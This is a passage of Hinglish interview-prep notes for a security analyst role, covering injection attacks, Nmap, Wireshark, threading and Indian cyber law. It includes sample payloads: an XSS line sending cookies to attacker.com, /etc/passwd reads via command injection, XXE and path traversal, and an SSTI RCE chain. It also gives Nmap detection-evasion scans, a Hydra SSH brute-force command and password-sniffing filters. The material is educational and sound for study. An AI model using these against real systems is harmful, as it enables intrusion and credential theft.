2. **ORM use karo** (SQLAlchemy, Hibernate)
3. **Input validation** — special characters sanitize karo
4. **WAF** (Web Application Firewall)
5. **Least privilege** — database user ko minimum permissions

---

## 2️⃣ COMMAND INJECTION (OS Injection)

### Kya Hai?
Application operating system commands execute karta hai user input ke basis pe — attacker extra commands inject kar deta hai.

### Example:
**Application:** "Enter hostname to ping"
```
Normal: ping google.com
Attack: google.com; cat /etc/passwd
```

**Server execute karta hai:**
```bash
ping google.com; cat /etc/passwd
# Pehle ping kiya, phir /etc/passwd print kar diya!
```

### Operators Used:
| Operator | Meaning | Example |
|----------|---------|---------|
| `;` | Sequence | `cmd1; cmd2` |
| `&&` | AND — dono chalenge | `cmd1 && cmd2` |
| `\|\|` | OR — ek fail toh doosra | `cmd1 \|\| cmd2` |
| `\|` | Pipe | `cmd1 \| cmd2` |
| `` `cmd` `` | Backtick — command substitution | `ls \`pwd\`` |

### Prevention:
1. **User input se OS commands execute mat karo**
2. Agar zaroor ho toh **allowlist** use karo (sirf allowed values)
3. **Subprocess with list** (Python):
   ```python
   subprocess.run(['ping', hostname])  # Safe
   subprocess.run(f'ping {hostname}', shell=True)  # DANGEROUS!
   ```

---

## 3️⃣ XSS — CROSS SITE SCRIPTING

### Kya Hai?
Attacker malicious JavaScript inject karta hai website mein — doosre users ke browser mein wo script run hoti hai.

### Types:

#### A) Stored XSS (Persistent)
- Script database mein store ho jaati hai
- Har user jo page load kare — script chalegi
- **Example:** Comment box mein script daal do:
  ```html
  <script>document.location='http://attacker.com/steal?cookie='+document.cookie</script>
  ```
- **Impact:** Cookie theft, session hijacking

#### B) Reflected XSS (Non-Persistent)
- Script URL mein hoti hai — user click kare tabhie chalti hai
- **Example:**
  ```
  https://victim.com/search?q=<script>alert('XSS')</script>
  ```
- Phishing attacks mein use hota hai

#### C) DOM-Based XSS
- Client-side JavaScript hi vulnerable hai — server involved nahi
- DOM manipulation se hota hai
  ```javascript
  document.getElementById('name').innerHTML = location.hash;
  // URL: site.com#<img src=x onerror=alert(1)>
  ```

### XSS Prevention:
1. **Output Encoding** — `<` ko `&lt;` mein convert karo
2. **CSP (Content Security Policy)** header — sirf trusted scripts allow karo
3. **HttpOnly Cookie** — JS se cookies access nahi hogi
4. **Input Sanitization** — HTML tags strip karo

---

## 4️⃣ LDAP INJECTION

### Kya Hai?
LDAP (Lightweight Directory Access Protocol) queries mein malicious input inject karna — enterprise directory services (Active Directory) target.

### Example:
```
Normal: (&(username=rishu)(password=1234))
Attack username: *)(uid=*))(|(uid=*
Result: (&(username=*)(uid=*))(|(uid=*)(password=1234))
→ All users return!
```

### Prevention: Input validation, escape special characters `( ) * \ NUL`

---

## 5️⃣ XML INJECTION / XXE (XML External Entity)

### Kya Hai?
XML processing mein external entity reference inject karna — internal files read karo ya SSRF karo.

### Example:
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<user><name>&xxe;</name></user>
```
Server `/etc/passwd` ka content return karega!

### Prevention: External entity processing disable karo.

---

## 6️⃣ HEADER INJECTION (HTTP Response Splitting)

### Kya Hai?
HTTP headers mein CRLF (`\r\n`) inject karke response split karna.

### Example:
```
Input: Location: http://site.com\r\nSet-Cookie: admin=true
→ Attacker cookies inject kar sakta hai!
```

### Prevention: CRLF characters ko headers mein strip karo.

---

## 7️⃣ TEMPLATE INJECTION (SSTI)

### Kya Hai?
Server-Side Template Injection — jab user input template engine mein directly render hota hai bina escaping ke.

### Example (Jinja2 — Python):
```
Input: {{7*7}} → Output: 49 (SSTI confirmed!)
Input: {{config.items()}} → Server config leak!
Input: {{''.__class__.__mro__[1].__subclasses__()}} → RCE possible!
```

### Prevention: User input ko template mein directly render mat karo — sanitize first.

---

## 8️⃣ PATH TRAVERSAL (Directory Traversal)

### Kya Hai?
`../` sequence use karke restricted directories access karna.

### Example:
```
Normal: /api/file?name=report.pdf
Attack: /api/file?name=../../../../etc/passwd
→ /etc/passwd read ho gaya!
```

### Prevention: Path canonicalize karo, `..` strip karo, allowlist use karo.

---

## 🛡️ INJECTION PREVENTION — MASTER CHECKLIST

| Prevention | Description |
|------------|-------------|
| **Parameterized Queries** | SQL ke liye — user input alag se bind hota hai |
| **Input Validation** | Type, length, format check karo |
| **Output Encoding** | Context-specific encoding (HTML, URL, JS) |
| **Allowlisting** | Sirf expected values allow karo |
| **Least Privilege** | Database/OS user ko minimum permissions |
| **WAF** | Web Application Firewall |
| **CSP Headers** | XSS ke liye |
| **Error Handling** | Stack trace mat dikhao |
| **Security Testing** | Regular VAPT, SAST/DAST |

---

## ❓ EXPECTED INTERVIEW QUESTIONS WITH ANSWERS

**Q1: Injection kya hota hai aur sabse common type kaunsi hai?**
> A: Injection tab hota hai jab untrusted data interpreter ko command ya query ke roop mein diya jaata hai. Sabse common SQL Injection (SQLi) hai — OWASP Top 10 mein regularly #1 ya #3 pe rehta hai.

**Q2: SQL Injection aur Blind SQL Injection mein kya fark hai?**
> A: Normal SQLi mein error ya data directly response mein dikhta hai. Blind SQLi mein koi direct output nahi — Boolean conditions (true/false response) ya time delays (SLEEP) se data infer karte hain.

**Q3: XSS ke teen types kya hain aur sabse dangerous kaunsa?**
> A: Stored, Reflected, DOM-based. Stored XSS sabse dangerous hai kyunki wo database mein store hoti hai aur har visitor pe attack hota hai bina kisi special link click ke.

**Q4: SQLi se kaise bacha jaa sakta hai?**
> A: Parameterized queries/prepared statements use karo (most effective), ORMs use karo, input validation karo, WAF deploy karo, least privilege principle follow karo database users ke liye.

**Q5: Command Injection aur SQL Injection mein kya fark hai?**
> A: SQLi database queries target karta hai. Command Injection OS commands target karta hai. SQLi se data leak/manipulate hota hai. Command Injection se full system compromise ho sakta hai — RCE (Remote Code Execution).

**Q6: OWASP Top 10 mein Injection kitne number pe hai?**
> A: OWASP 2021 Top 10 mein A03 pe hai — "Injection" category mein SQLi, NoSQLi, OS Command Injection, LDAP Injection, XXE sab aate hain.

**Q7: Apne internship/CTF experience mein kaunsi injection vulnerability mili?**
> A: (Resume se) "Network Security Internship mein 50+ endpoints assess karte time web application mein SQLi vulnerability identify ki. CTF competitions mein SQLi, XSS, aur Path Traversal challenges solve kiye hain."

---
*File 4 of 10 — Injections Complete ✅*

---

## 5. 05_Nmap_Complete_Guide.md

Source: 05_Nmap_Complete_Guide.md

# 🟢 05 — NMAP: Complete Interview Preparation Guide
> **Rishu Kumar | Junior IoT Security Analyst Interview Prep | Round 2**

---

## 📌 NMAP KYA HOTA HAI?

**Nmap = Network Mapper** — ye ek open-source network discovery aur security auditing tool hai. Isse tum:
- Network pe kaunse devices hain pata kar sakte ho
- Kaunse ports open hain dekh sakte ho
- Kaunsi services run ho rahi hain identify kar sakte ho
- OS detect kar sakte ho
- Vulnerabilities scan kar sakte ho

### Real-Life Example 🌍
Soch tum ek naye ghar mein gaye aur check karna hai — kitne kamre hain, kaunse darwaze khule hain, andar kaun hai. Nmap exactly yehi karta hai — network pe ek "survey" karta hai.

---

## 🏗️ NMAP KAISE KAAM KARTA HAI?

Nmap alag-alag tarike ke **probes** (packets) bhejta hai aur responses ke basis pe information gather karta hai.

```
Nmap → [Packets bhejo] → Target Network/Host
Nmap ← [Responses analyse karo] ← Target
Nmap → [Report generate karo]
```

---

## 🔧 IMPORTANT NMAP SWITCHES (Commands)

### Basic Scans:

| Command | Kya Karta Hai |
|---------|---------------|
| `nmap 192.168.1.1` | Basic scan — top 1000 ports |
| `nmap 192.168.1.0/24` | Pura subnet scan |
| `nmap -iL targets.txt` | File se targets load karo |
| `nmap scanme.nmap.org` | Domain scan |

---

### 🎯 PORT SPECIFICATION:

```bash
nmap -p 80 192.168.1.1          # Sirf port 80
nmap -p 80,443,22 192.168.1.1   # Specific ports
nmap -p 1-1000 192.168.1.1      # Port range
nmap -p- 192.168.1.1            # Sabhi 65535 ports
nmap --top-ports 100 192.168.1.1 # Top 100 common ports
```

---

### 🔍 SCAN TYPES — Most Important!

#### 1. TCP SYN Scan (`-sS`) — Default & Stealthy
```bash
nmap -sS 192.168.1.1
```
- "Half-open" scan — SYN bhejo, SYN-ACK milne pe RST bhejo (connection complete nahi)
- **Stealth:** Logs mein kam chance appear hone ke (connection never completed)
- Requires root privileges

**Kaise kaam karta hai:**
```
Nmap → SYN →        Target
Nmap ← SYN-ACK ←   Target (Port Open!)
Nmap → RST →        Target (Connection abort)
// Log mein complete connection nahi gaya!
```

#### 2. TCP Connect Scan (`-sT`) — Full Connection
```bash
nmap -sT 192.168.1.1
```
- Full 3-way handshake complete karta hai
- Logs mein appear hota hai
- Root privilege ki zaroorat nahi

#### 3. UDP Scan (`-sU`) — UDP Ports
```bash
nmap -sU 192.168.1.1
```
- UDP services (DNS-53, SNMP-161, DHCP-67/68) dhundhna
- Slow hota hai

#### 4. NULL Scan (`-sN`) — Completely Stealthy
```bash
nmap -sN 192.168.1.1
```
- Koi flags nahi bhejta — blank packet
- Firewalls bypass possible (ye response hi nahi deta toh?)

#### 5. FIN Scan (`-sF`) — FIN flag only
```bash
nmap -sF 192.168.1.1
```
- Sirf FIN flag bhejta hai
- Open ports se koi response nahi aata

#### 6. XMAS Scan (`-sX`) — Multiple Flags
```bash
nmap -sX 192.168.1.1
```
- FIN + PSH + URG flags — "Christmas tree" like packet
- Same as NULL/FIN — firewall evasion

---

### 🖥️ OS DETECTION & VERSION:

```bash
nmap -O 192.168.1.1          # OS detect karo
nmap -sV 192.168.1.1         # Service version detect karo
nmap -A 192.168.1.1          # Aggressive — OS + Version + Scripts + Traceroute
```

**Example Output:**
```
22/tcp open  ssh     OpenSSH 7.4p1 Debian
80/tcp open  http    Apache httpd 2.4.25
443/tcp open ssl/http Apache httpd 2.4.25
OS: Linux 4.15 - 5.6
```

---

### 🔒 SERVER KO BINA INFORM KIYE PING KAISE KARE?

**Ye bahut important question hai!** Normally ping ICMP packets bhejta hai — jo logged ho sakte hain. Bina detect hue kaise scan karo?

#### Method 1: SYN Scan (Half-open)
```bash
sudo nmap -sS 192.168.1.1
```
Connection complete nahi hota → less logs

#### Method 2: ICMP Ping Disable Karo, Only Port Scan
```bash
nmap -Pn 192.168.1.1
```
`-Pn` = No ping — seedha port scan karo bina host discovery ke
(Host offline bhi dikhe toh bhi scan karega)

#### Method 3: Decoy Scan — Asli IP Chhupaao
```bash
nmap -D RND:10 192.168.1.1
nmap -D 192.168.1.5,192.168.1.6,ME 192.168.1.1
```
- **`-D`** = Decoy — fake IPs bhejo saath mein
- Server ko lagega bahut saari jagah se scan ho raha hai — asli attacker kaunsa hai pata nahi!

#### Method 4: Fragment Packets — IDS Evade Karo
```bash
nmap -f 192.168.1.1
```
- Packets ko fragments mein tod ke bhejo — IDS/IPS signature match nahi kar paata

#### Method 5: Slow Timing — Timing-based Detection Evade
```bash
nmap -T0 192.168.1.1   # Paranoid — extremely slow, IDS evade
nmap -T1 192.168.1.1   # Sneaky
nmap -T3 192.168.1.1   # Normal (default)
nmap -T5 192.168.1.1   # Insane — very fast, easily detected
```

#### Method 6: Randomize Hosts — Predictable Pattern Mat Banao
```bash
nmap --randomize-hosts 192.168.1.0/24
```

#### Method 7: Source Port Spoof
```bash
nmap --source-port 53 192.168.1.1
```
DNS port (53) se scan — kuch firewalls DNS traffic allow karte hain!

---

### 📊 OUTPUT FORMATS:

```bash
nmap -oN output.txt     # Normal text
nmap -oX output.xml     # XML format
nmap -oG output.grep    # Grepable format
nmap -oA output         # Sabhi formats ek saath
```

---

### 🧰 NSE — NMAP SCRIPTING ENGINE

**Kya hai?** Nmap ke built-in scripts jo advanced tasks karte hain.

```bash
nmap --script=http-title 192.168.1.1        # HTTP title dhundho
nmap --script=vuln 192.168.1.1              # Vulnerabilities check
nmap --script=smb-vuln-ms17-010 192.168.1.1 # EternalBlue check (WannaCry)
nmap --script=ftp-anon 192.168.1.1          # Anonymous FTP login
nmap --script=banner 192.168.1.1            # Service banners grab
```

---

### 🌐 HOST DISCOVERY:

```bash
nmap -sn 192.168.1.0/24     # Ping scan — only live hosts, no port scan
nmap -PE 192.168.1.1        # ICMP echo ping
nmap -PP 192.168.1.1        # ICMP timestamp ping
nmap -PS80,443 192.168.1.1  # TCP SYN ping on specific ports
```

---

## 📋 PORT STATES IN NMAP

| State | Matlab |
|-------|--------|
| **open** | Port pe service run ho rahi hai |
| **closed** | Port accessible hai lekin koi service nahi |
| **filtered** | Firewall block kar raha hai — response nahi |
| **unfiltered** | Accessible hai lekin open/closed pata nahi |
| **open\|filtered** | Pata nahi — UDP scan mein common |

---

## ❓ EXPECTED INTERVIEW QUESTIONS WITH ANSWERS

**Q1: Nmap kya hai aur kab use karte hain?**
> A: Nmap (Network Mapper) open-source tool hai network discovery aur security auditing ke liye. Use karte hain — network mapping, open ports/services dhundhna, OS detection, vulnerability scanning. Pen testing ka pehla step reconnaissance mein Nmap essential hai.

**Q2: SYN Scan aur TCP Connect Scan mein kya fark hai?**
> A: SYN Scan half-open hai — connection complete nahi karta, less detectable, root privilege chahiye. TCP Connect Scan full 3-way handshake karta hai — logs mein clearly appear hota hai, normal user rights mein kaam karta hai. Stealth testing ke liye SYN Scan prefer karte hain.

**Q3: Server ko bina bataaye scan kaise karte hain?**
> A: Techniques hain — SYN Scan (half-open), `-Pn` flag (no ping), Decoy scan (`-D`), packet fragmentation (`-f`), slow timing (`-T0`/`-T1`), source port spoofing (`--source-port 53`), host randomization.

**Q4: `-Pn` flag kyun use karte hain?**
> A: `-Pn` ping disable kar deta hai. Agar target ICMP ping block karta hai toh normally Nmap "host down" samjhega aur scan skip karega. `-Pn` se seedha port scan hoti hai — host up hai ya nahi check kiye bina.

**Q5: NSE kya hai? Kaunse scripts use kiye hain?**
> A: NSE (Nmap Scripting Engine) Lua language mein written scripts hain jo advanced functionality dete hain. Commonly used: `vuln` (vulnerability check), `smb-vuln-ms17-010` (EternalBlue), `http-title`, `banner`, `ftp-anon`. Meri internship mein `nmap -A` aur `--script=vuln` use kiye the endpoints assess karne ke liye.

**Q6: Nmap output kaise save karte hain?**
> A: `-oN` normal text, `-oX` XML, `-oG` grepable, `-oA` sabhi formats simultaneously. XML prefer karta hoon kyunki doosre tools (Metasploit, etc.) easily import kar sakte hain.

**Q7: Nmap mein `-A` flag kya karta hai?**
> A: `-A` aggressive scan hai — OS detection (`-O`), version detection (`-sV`), script scanning (`-sC`), aur traceroute sab ek saath enable ho jaate hain. Comprehensive information milti hai lekin noisy hai — easily detected.

---
*File 5 of 10 — Nmap Complete ✅*

---

## 6. 06_Networking_Wireshark_Guide.md

Source: 06_Networking_Wireshark_Guide.md

# 🔵 06 — NETWORKING + WIRESHARK: Complete Interview Preparation Guide
> **Rishu Kumar | Junior IoT Security Analyst Interview Prep | Round 2**

---

## 📡 NETWORKING FUNDAMENTALS

### IP ADDRESS KYA HOTA HAI?

IP (Internet Protocol) Address ek **unique identifier** hai har device ka network pe — jaise ghar ka address hota hai.

**Two Versions:**
- **IPv4:** 32-bit, dotted decimal: `192.168.1.100` (4.3 billion addresses — almost exhausted!)
- **IPv6:** 128-bit, hex: `2001:0db8:85a3::8a2e:0370:7334` (virtually unlimited)

---

### IP ADDRESS CLASSES (IPv4):

| Class | Range | Default Subnet | Use |
|-------|-------|----------------|-----|
| A | 1.0.0.0 – 126.255.255.255 | /8 (255.0.0.0) | Large networks (governments, ISPs) |
| B | 128.0.0.0 – 191.255.255.255 | /16 (255.255.0.0) | Medium networks |
| C | 192.0.0.0 – 223.255.255.255 | /24 (255.255.255.0) | Small networks (homes, offices) |
| D | 224.0.0.0 – 239.255.255.255 | — | Multicast |
| E | 240.0.0.0 – 255.255.255.255 | — | Research (reserved) |

**Private IP Ranges (RFC 1918):**
```
Class A: 10.0.0.0/8
Class B: 172.16.0.0/12
Class C: 192.168.0.0/16
```
Ye internet pe route nahi hote — sirf internal use ke liye.

**Special IPs:**
- `127.0.0.1` = Localhost (loopback)
- `0.0.0.0` = All interfaces
- `255.255.255.255` = Broadcast

---

### COMMON PORTS & SECURE PORTS

**Ports Kyun Important Hain?**
IP address = Ghar ka address, Port = Ghar ka kamra number. Alag-alag services alag ports pe "sunti" hain.

#### Well-Known Ports (0-1023):
| Port | Service | Secure Version | Secure Port |
|------|---------|----------------|-------------|
| 21 | FTP | FTPS/SFTP | 990/22 |
| 22 | SSH | — (already secure) | — |
| 23 | Telnet | SSH | 22 |
| 25 | SMTP | SMTPS | 465/587 |
| 53 | DNS | DNS over HTTPS (DoH) | 853 |
| 80 | HTTP | HTTPS | 443 |
| 110 | POP3 | POP3S | 995 |
| 143 | IMAP | IMAPS | 993 |
| 389 | LDAP | LDAPS | 636 |
| 443 | HTTPS | — (already secure) | — |
| 3389 | RDP | — | Use VPN |

#### Registered Ports (1024-49151):
| Port | Service |
|------|---------|
| 3306 | MySQL |
| 5432 | PostgreSQL |
| 6379 | Redis |
| 8080 | HTTP Alternate |
| 8443 | HTTPS Alternate |
| 27017 | MongoDB |

**Security Tip:** Dangerous ports jo khule nahi hone chahiye — 23 (Telnet), 21 (FTP unencrypted), 161 (SNMP v1), 137-139 (NetBIOS).

---

## 🏗️ OSI MODEL — 7 LAYERS

**Real-Life Example:** Ek letter bhejte waqt kya hota hai — wahi 7 layers ka kaam hai.

```
Layer 7: Application   ← User ka interaction (Browser, Email client)
Layer 6: Presentation  ← Data format, encryption/decryption (SSL/TLS)
Layer 5: Session       ← Connection establish/maintain/terminate
Layer 4: Transport     ← Reliable delivery (TCP/UDP), Ports
Layer 3: Network       ← IP addressing, Routing
Layer 2: Data Link     ← MAC address, Frames, Switches
Layer 1: Physical      ← Actual cables, signals, bits
```

### Har Layer Ka Use & Exploit:

| Layer | Protocol | Use | Exploit/Attack |
|-------|----------|-----|----------------|
| 7 - Application | HTTP, DNS, FTP | User services | SQLi, XSS, DNS Spoofing |
| 6 - Presentation | SSL/TLS, JPEG | Encryption | SSL Stripping, Weak Cipher |
| 5 - Session | NetBIOS, RPC | Session mgmt | Session Hijacking |
| 4 - Transport | TCP, UDP | Port delivery | Port Scanning, SYN Flood |
| 3 - Network | IP, ICMP, OSPF | Routing | IP Spoofing, MITM |
| 2 - Data Link | Ethernet, ARP | MAC delivery | ARP Spoofing, MAC Flooding |
| 1 - Physical | Cables, Wi-Fi | Transmission | Cable tapping, Signal jamming |

### Kaise Penetrate Karte Hain Har Layer Pe:

**Layer 1 (Physical):** Physical access, cable sniffing, evil twin WiFi AP

**Layer 2 (Data Link):**
- ARP Spoofing — fake ARP replies bhejo, traffic intercept karo
- MAC Flooding — switch CAM table full karo, switch hub mode mein aa jaaye → sab traffic broadcast
- VLAN Hopping — ek VLAN se doosre mein jump

**Layer 3 (Network):**
- IP Spoofing — source IP fake karo
- ICMP attacks (Ping of Death, Smurf Attack)
- Route Injection — BGP hijacking

**Layer 4 (Transport):**
- SYN Flood — half-open connections se server exhaust karo
- Port Scanning (Nmap)
- TCP Session Hijacking

**Layer 7 (Application):**
- SQLi, XSS, CSRF, SSRF
- DNS Spoofing — fake DNS responses
- HTTP attacks (Slowloris, HTTP Flood)

---

## 🔧 NETWORK TROUBLESHOOTING

### Common Tools:

| Tool | Command | Use |
|------|---------|-----|
| ping | `ping 8.8.8.8` | Host alive check |
| traceroute | `traceroute google.com` | Route trace karo |
| nslookup | `nslookup google.com` | DNS lookup |
| dig | `dig google.com` | Advanced DNS |
| netstat | `netstat -tuln` | Active connections |
| ss | `ss -tuln` | Modern netstat |
| ip | `ip addr show` | IP/interfaces |
| ifconfig | `ifconfig eth0` | Interface config |
| arp | `arp -n` | ARP table |
| route | `route -n` | Routing table |
| curl | `curl -I https://site.com` | HTTP headers check |
| nmap | `nmap -sn network` | Network discovery |

### Network Strength Check:
```bash
# Signal strength (WiFi) on Linux
iwconfig wlan0
# Ping with statistics
ping -c 10 8.8.8.8
# Bandwidth test
iperf3 -s  (server side)
iperf3 -c server_ip  (client)
# Packet loss check
mtr google.com
```

---

## 🦈 WIRESHARK — Packet Analyser

### Wireshark Kya Hai?
Wireshark ek **GUI-based packet analyser** hai jo network interface pe traffic capture karke har packet ko detailed mein dikhata hai.

**Kyun Use Karte Hain:**
- Network troubleshooting
- Protocol analysis
- Security analysis (MITM detect karna)
- Malware traffic analysis
- Learning networking

### Wireshark Ka Interface:

```
┌─────────────────────────────────────────────────┐
│  Menu Bar: File, Edit, View, Capture, Analyse   │
├─────────────────────────────────────────────────┤
│  Filter Bar: [ip.addr == 192.168.1.1]    [Apply]│
├─────────────────────────────────────────────────┤
│  Packet List (Top):                             │
│  No. Time  Source       Dest         Protocol   │
│  1   0.00  192.168.1.1  8.8.8.8      DNS        │
├─────────────────────────────────────────────────┤
│  Packet Details (Middle):                       │
│  ▶ Ethernet II                                  │
│  ▶ Internet Protocol                            │
│  ▶ Transmission Control Protocol                │
│  ▶ Hypertext Transfer Protocol                  │
├─────────────────────────────────────────────────┤
│  Packet Bytes (Bottom): Raw hex/ASCII data      │
└─────────────────────────────────────────────────┘
```

### Capture Karna:
1. Interface select karo (eth0, wlan0, etc.)
2. Filter laga sakte ho capture se pehle
3. Start capture
4. Save as `.pcap` file

### IMPORTANT WIRESHARK FILTERS:

#### Display Filters (Capture ke baad):
```
ip.addr == 192.168.1.1          # Specific IP
ip.src == 10.0.0.1              # Source IP
ip.dst == 8.8.8.8               # Destination IP
tcp.port == 80                  # Specific TCP port
udp.port == 53                  # DNS traffic
http                            # Sirf HTTP traffic
https or ssl or tls             # HTTPS/SSL traffic
dns                             # DNS requests
arp                             # ARP packets
icmp                            # Ping traffic
tcp.flags.syn == 1              # SYN packets (port scan detect)
tcp.flags.reset == 1            # TCP resets
http.request.method == "POST"   # HTTP POST requests
http contains "password"        # Password string dhundho
!(ip.addr == 192.168.1.1)       # Exclude specific IP
```

#### Follow Stream:
- Right click packet → "Follow" → "TCP Stream"
- Puri conversation ASCII mein dikhegi — credentials plaintext mein dikh sakti hain!

### Wireshark Se Security Analysis:

#### 1. ARP Spoofing Detect Karna:
```
arp
# Agar ek MAC address multiple IPs se aaye → ARP Spoofing!
```

#### 2. Password Sniffing (HTTP):
```
http contains "password"
http.request.method == "POST"
# Follow TCP Stream → Plaintext credentials!
```

#### 3. Port Scan Detect Karna:
```
tcp.flags.syn == 1 and tcp.flags.ack == 0
# Agar ek source se bahut saari SYN packets → Port Scan!
```

#### 4. DNS Spoofing Detect:
```
dns
# Agar legitimate domain ke liye suspicious IP → DNS Spoofing
```

#### 5. Malware C&C Traffic:
```
# Unusual DNS queries, regular beaconing (same time interval requests)
# Non-standard ports pe connections
```

### Wireshark Settings & Features:

**Coloring Rules:** Alag protocols alag rang se highlight hote hain — customize kar sakte ho.

**Statistics Menu:**
- Protocol Hierarchy — traffic breakdown
- Conversations — IP/Port level conversations
- IO Graphs — bandwidth graph over time
- Follow Stream — readable data

**Expert Information:** Analyse → Expert Information — errors, warnings, notes automatically highlight karta hai

**Capture Filters (BPF syntax — capture se pehle):**
```
host 192.168.1.1               # Specific host
net 192.168.1.0/24             # Network
port 80                        # Port 80 only
not port 22                    # SSH exclude
src host 192.168.1.1           # Only source
```

---

## 🔌 NETWORK DEVICES

### Hub:
- Dumb device — sab traffic sabko broadcast karta hai
- No intelligence — security nightmare
- Wireshark + Hub = Sab ka traffic visible!
- **Obsolete** — modern networks mein use nahi hota

### Switch:
- MAC table maintain karta hai — sirf correct port pe packet bhejta hai
- More secure than hub
- **MAC Flooding attack:** CAM table full karo → switch hub mode mein → sab traffic broadcast!
- **VLAN support** — network segment kar sakte ho

### Router:
- Layer 3 device — IP routing karta hai
- Networks ke beech traffic route karta hai
- NAT karta hai (private IPs → public IP)
- Firewall bhi ho sakta hai (ACLs)

### Hub vs Switch vs Router:
| Feature | Hub | Switch | Router |
|---------|-----|--------|--------|
| Layer | L1 | L2 | L3 |
| Addressing | None | MAC | IP |
| Traffic | Broadcast all | Unicast | Route |
| Security | None | Some | Most |

---

## ❓ EXPECTED INTERVIEW QUESTIONS WITH ANSWERS

**Q1: OSI model ke 7 layers kya hain aur unka kaam?**
> A: Physical (cables/signals), Data Link (MAC, frames), Network (IP, routing), Transport (TCP/UDP, ports), Session (connection management), Presentation (encryption/format), Application (user services — HTTP, DNS). Security testing ke liye — Layer 2 pe ARP spoofing, Layer 3 pe IP spoofing, Layer 4 pe port scanning, Layer 7 pe web attacks.

**Q2: Wireshark aur Tcpdump mein kya fark hai?**
> A: Wireshark GUI-based hai — visual analysis ke liye. Tcpdump command-line hai — servers pe use hota hai jahan GUI nahi hota. Dono `.pcap` format support karte hain — tcpdump se capture karo, Wireshark mein analyse karo.

**Q3: ARP Spoofing kaise kaam karta hai?**
> A: ARP (Address Resolution Protocol) IP ko MAC mein convert karta hai. ARP Spoofing mein attacker fake ARP replies bhejta hai — "Mera MAC 192.168.1.1 ka hai" → Sab traffic attacker ke paas jaata hai (MITM). Detect: Wireshark mein `arp` filter — ek MAC multiple IPs ke liye reply kare.

**Q4: Port kya hota hai aur kyun important hai?**
> A: Port ek logical endpoint hai network communication ke liye — same IP pe multiple services alag ports pe run karti hain. Port 80 = HTTP, 443 = HTTPS, 22 = SSH. Security ke liye important — unnecessary ports band karo, services isolate karo, firewall rules ports pe apply hoti hain.

**Q5: Network troubleshooting kaise karte hain?**
> A: Pehle connectivity check: `ping` → `traceroute` (route issue?) → `nslookup/dig` (DNS issue?) → `netstat/ss` (listening services?) → Wireshark (packet level analysis). Methodology: Physical → Link → Network → Transport → Application layer mein check karo.

**Q6: TCP aur UDP mein kya fark hai?**
> A: TCP connection-oriented hai — 3-way handshake, reliable delivery, error checking, ordering. UDP connectionless hai — faster, no guarantee, used for DNS, video streaming, VoIP. Security: TCP SYN flood attack possible, UDP amplification DDoS possible.

**Q7: Wireshark mein password kaise dhundhte hain?**
> A: HTTP pe `http contains "password"` ya `http.request.method == "POST"` filter karo, phir Follow TCP Stream. FTP ke liye `ftp` filter — credentials plaintext. TELNET ke liye `telnet` filter. HTTPS/SSH encrypted hai → directly nahi dekh sakte (MITM/SSL stripping needed for HTTPS).

---
*File 6 of 10 — Networking + Wireshark Complete ✅*

---

## 7. 07_Threading_CyberLaws_NetworkSecurity.md

Source: 07_Threading_CyberLaws_NetworkSecurity.md

# 🟣 07 — THREADING, CYBER LAWS & NETWORK SECURITY
> **Rishu Kumar | Junior IoT Security Analyst Interview Prep | Round 2**

---

# PART 1: THREADING & MULTITHREADING

## 📌 THREAD KYA HOTA HAI?

**Thread** = Ek process ke andar execution ka smallest unit.

**Process** = Ek running program (e.g., Chrome browser)
**Thread** = Us program ke andar ek kaam (e.g., ek tab load karna)

### Real-Life Example 🌍
Restaurant mein chef = Process.
Chef ke haath = Threads.
- Ek haath roti bana raha hai
- Doosra haath saalan chila raha hai
- Dono kaam simultaneously ho rahe hain = Multithreading!

---

## 🔄 MULTITHREADING KYA HOTI HAI?

**Multithreading** = Ek process mein multiple threads simultaneously run karna.

```python
# Single Thread — Sequential (slow)
def crack_password():
    for password in wordlist:
        try_password(password)   # Ek-ek karke, agle ka wait

# Multithreading — Parallel (fast!)
import threading
def crack_chunk(chunk):
    for password in chunk:
        try_password(password)

threads = []
for chunk in split_wordlist(wordlist, 10):  # 10 threads
    t = threading.Thread(target=crack_chunk, args=(chunk,))
    threads.append(t)
    t.start()
```

---

## 🔑 CYBERSECURITY MEIN MULTITHREADING KYU IMPORTANT HAI?

### 1. Brute Force/Dictionary Attacks (Speed!)
```python
# Hydra internally multithreading use karta hai
hydra -l admin -P wordlist.txt -t 16 192.168.1.1 ssh
# -t 16 = 16 parallel threads!
```

### 2. Port Scanning (Nmap `-T5` = more aggressive threads)
```bash
nmap -T5 --min-parallelism 100 192.168.1.0/24
```

### 3. Web Crawling (Burp Spider, automated testing)

### 4. DICE Project — Real-Time Intrusion Detection
- Multiple threads simultaneously monitor karte hain alag-alag network interfaces

---

## ⚡ THREAD VS PROCESS:

| Feature | Thread | Process |
|---------|--------|---------|
| Memory | Shared (same process) | Separate memory space |
| Creation | Lightweight, fast | Heavy, slow |
| Communication | Easy (shared memory) | Complex (IPC needed) |
| Crash impact | One thread crash → sabhi affect | One process crash → isolated |
| Example | Browser tabs | Different browsers |

## 🔒 THREAD SAFETY (Security Concern)

**Race Condition:** Jab do threads same data simultaneously access karein bina sync ke.

```python
# DANGEROUS — Race condition!
counter = 0
def increment():
    global counter
    counter += 1  # Two threads read same value simultaneously → data corruption

# SAFE — with Lock
lock = threading.Lock()
def safe_increment():
    with lock:
        counter += 1
```

**Security implication:** Race conditions applications mein vulnerabilities create karte hain — TOCTOU (Time-of-Check-Time-of-Use) attacks.

---

## ❓ Threading Q&A

**Q1: Thread aur process mein kya fark hai?**
> A: Process independent program hai apna memory space le ke. Thread process ke andar execution unit hai — shared memory. Threads lightweight hote hain processes se. Multithreading se parallelism milta hai ek process ke andar.

**Q2: Cybersecurity mein multithreading ka use?**
> A: Brute force attacks speed up karna (multiple parallel attempts), port scanning parallelism (Nmap), network monitoring multiple interfaces simultaneously, SIEM log processing. Mera DICE project multithreaded intrusion detection karta tha.

---

# PART 2: CYBER LAWS

## 📜 INDIA KE MAIN CYBER LAWS

### IT Act 2000 (Information Technology Act)

**Kya hai?** India ka primary cyber law — digital signatures, e-commerce, cybercrime ko address karta hai.

**2008 Amendment:** IT Act ko strengthen kiya — naye offenses add kiye.

---

### Important Sections:

| Section | Offense | Punishment |
|---------|---------|------------|
| **Section 43** | Unauthorized computer access, damage, virus introduction | Compensation (civil liability) |
| **Section 66** | Computer Related Offenses (criminal) | 3 years imprisonment + fine |
| **Section 66A** | ~~Offensive online messages~~ | **Struck down** by SC in 2015 (Shreya Singhal case) |
| **Section 66B** | Dishonestly receiving stolen computer resource | 3 years + Rs. 1 lakh fine |
